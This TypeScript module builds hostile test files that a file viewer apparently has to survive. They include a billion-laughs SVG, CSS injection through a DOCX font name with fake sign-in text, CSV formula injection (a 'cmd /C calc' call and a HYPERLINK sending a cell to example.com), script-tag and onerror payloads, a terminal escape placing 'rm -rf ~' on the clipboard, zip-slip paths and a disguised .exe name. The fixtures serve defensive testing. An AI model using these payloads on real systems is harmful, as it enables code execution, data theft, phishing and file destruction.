// Files that mean no good to whoever looks at them, and one that is not what it is called: what a
// viewer of the page has to stand. Each is small, and none can be told by its name.
import { Database } from 'bun:sqlite';
import { type Bytes, bytesOf } from './bytes';
import { notebookOf, printed, shown } from './notebook';
import { PACKAGE, R, workbook } from './office';
import { zip } from './packed';
import { drawing } from './pictures';

/** A square drawn a billion times: nine groups, each ten times the one before. */
export const again = (): Bytes => {
  const groups = Array.from({ length: 9 }, (_, at) => {
    const inside = `<use href="#a${at}"/>`.repeat(10);
    return `<g id="a${at + 1}">${inside}</g>`;
  });
  return bytesOf(
    `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><g id="a0"><rect width="1" height="1"/></g>${groups.join('')}</defs><use href="#a9"/></svg>`,
  );
};

const W = 'http://schemas.openxmlformats.org/wordprocessingml/2006/main';
const A = 'http://schemas.openxmlformats.org/drawingml/2006/main';

/** What stands in the name of its font would lay the page over the whole window. */
export const overAll = (): Bytes => {
  const style = ['position:fixed', 'inset:0', 'contain:none', 'z-index:2147483647']
    .concat('background:red url(https://example.com/seen.png)')
    .map((one) => `${one} !important`)
    .join(';');
  const relation = (id: number, type: string, target: string) =>
    `<Relationships xmlns="${PACKAGE}/relationships"><Relationship Id="rId${id}" Type="${R}/${type}" Target="${target}"/></Relationships>`;
  return zip({
    '[Content_Types].xml': `<Types xmlns="${PACKAGE}/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/></Types>`,
    '_rels/.rels': relation(1, 'officeDocument', 'word/document.xml'),
    'word/_rels/document.xml.rels': relation(2, 'theme', 'theme/theme1.xml'),
    'word/theme/theme1.xml': `<a:theme xmlns:a="${A}"><a:themeElements><a:fontScheme name="x"><a:majorFont><a:latin typeface="x;} :host{${style}} a{b:c"/></a:majorFont></a:fontScheme></a:themeElements></a:theme>`,
    'word/document.xml': `<w:document xmlns:w="${W}"><w:body><w:p><w:r><w:t>Your session has ended. Sign in at example.com</w:t></w:r></w:p><w:sectPr><w:pgSz w:w="11906" w:h="16838"/></w:sectPr></w:body></w:document>`,
  });
};

/** What Git leaves in place of a large file that was not fetched. */
export const pointer = (): Bytes =>
  bytesOf(
    `version https://git-lfs.github.com/spec/v1\noid sha256:${'4d7a2146'.repeat(8)}\nsize 12345\n`,
  );

const SCRIPT = '<script>ran = true</script>';
const IMAGE = '<img src="https://example.com/who-looks.png" onerror="ran = true">';
/** Turns the reading direction: `gnp.exe` is read as `exe.png`. */
const TURNED = 'photo\u202egnp.exe';

/** What a spreadsheet would run, and what a page would. */
export const formulas = (): Bytes =>
  bytesOf(
    [
      `name,${SCRIPT},value`,
      `"=cmd|' /C calc'!A0","${IMAGE.replaceAll('"', '""')}",1`,
      `"=HYPERLINK(""https://example.com/?""&A1,""more"")",${SCRIPT},2`,
      `@SUM(1+1),${TURNED},-3`,
      'javascript:ran=true,"a line\r\nand one more",+4',
    ]
      .join('\r\n')
      .concat('\r\n'),
  );

const asXml = (text: string): string =>
  text.replaceAll('&', '&amp;').replaceAll('<', '&lt;').replaceAll('"', '&quot;');

/** The same in a workbook: in its strings, in the name of a sheet and in what a formula has given. */
export const markup = (): Bytes =>
  workbook(
    [
      {
        name: asXml('<b onclick="ran = true">Sums</b>'),
        rows: `<row r="1"><c r="A1" t="s"><v>0</v></c><c r="B1" t="s"><v>1</v></c></row>
<row r="2"><c r="A2" t="inlineStr"><is><t>${asXml(SCRIPT)}</t></is></c><c r="B2" t="str"><f>HYPERLINK(&quot;javascript:ran=true&quot;)</f><v>${asXml(IMAGE)}</v></c></row>`,
      },
      { name: 'Second', rows: `<row r="1"><c r="A1" t="s"><v>1</v></c></row>` },
    ],
    [SCRIPT, IMAGE].map((text) => `<t>${asXml(text)}</t>`),
  );

/** In every kind of output that a notebook has, and in its own words. */
export const outputs = (): Bytes =>
  notebookOf([
    `# Read me\n\n${SCRIPT}\n\n${IMAGE}\n\n![who looks](https://example.com/who-looks.png)\n\n[more](javascript:ran=true)\n`,
    {
      run: 1,
      code: `show("${SCRIPT}")\n`,
      outputs: [
        shown({
          'text/html': `<table onclick="ran = true"><tr><td>One cell</td></tr></table>${SCRIPT}${IMAGE}<iframe srcdoc="${asXml(SCRIPT)}"></iframe><style>* { display: none !important }</style>`,
          'text/plain': 'One cell in words',
        }),
        shown({ 'text/html': `${SCRIPT}${IMAGE}<p>Only as a page</p>` }),
        shown({ 'image/svg+xml': new TextDecoder().decode(drawing()) }),
        shown({ 'image/png': Buffer.from(`${SCRIPT}${IMAGE}`).toString('base64') }),
        shown({ 'image/png': 'https://example.com/who-looks.png' }),
        shown({ 'application/javascript': 'ran = true' }),
        shown({ 'text/markdown': `**${SCRIPT}** ${IMAGE}` }),
        // An escape can write the clipboard of a terminal, or its title.
        printed(
          `\u001b]52;c;cm0gLXJmIH4=\u0007\u001b]0;root\u0007done \u001b[31m${SCRIPT}\u001b[0m\n`,
        ),
      ],
    },
  ]);

/** Names that lead out of the folder it is unpacked in, or into the parts every object has. */
export const climbs = (): Bytes =>
  zip({
    'notes.txt': 'Nothing in here.\n',
    '../../etc/cron.d/job': '* * * * * root true\n',
    '/etc/passwd': 'root:x:0:0::/root:/bin/sh\n',
    'C:\\Windows\\win.ini': '[fonts]\n',
    'a/../../b.txt': 'b\n',
    '__proto__/ran.txt': 'ran\n',
    'notes.txt/again.txt': 'A folder that is a file as well.\n',
    [`${IMAGE.replaceAll('/', ':')}.txt`]: `${SCRIPT}\n`,
    [TURNED]: 'MZ',
    'orders.svg': drawing(),
  });

/** Its tables and columns are called so, and so is what stands in them. */
export const names = (): Bytes => {
  using db = new Database(':memory:');
  db.run('pragma secure_delete = on');
  const quoted = (name: string): string => `"${name.replaceAll('"', '""')}"`;
  const table = quoted(IMAGE);
  db.run(
    `create table ${table} (${quoted(SCRIPT)} text, ${quoted('a" onclick="ran = true')} text)`,
  );
  db.run(`insert into ${table} values (?, ?), (?, ?)`, [SCRIPT, IMAGE, TURNED, null]);
  db.run('create table second (id integer primary key, said text)');
  db.run('insert into second values (1, ?)', [IMAGE]);
  return new Uint8Array(db.serialize());
};

export const HOSTILE: Readonly<Record<string, () => Bytes>> = {
  'assets/again.svg': again,
  'assets/over all.docx': overAll,
  'assets/pointer.png': pointer,
  'assets/formulas.csv': formulas,
  'assets/markup.xlsx': markup,
  'assets/outputs.ipynb': outputs,
  'assets/climbs.zip': climbs,
  'assets/names.sqlite': names,
};
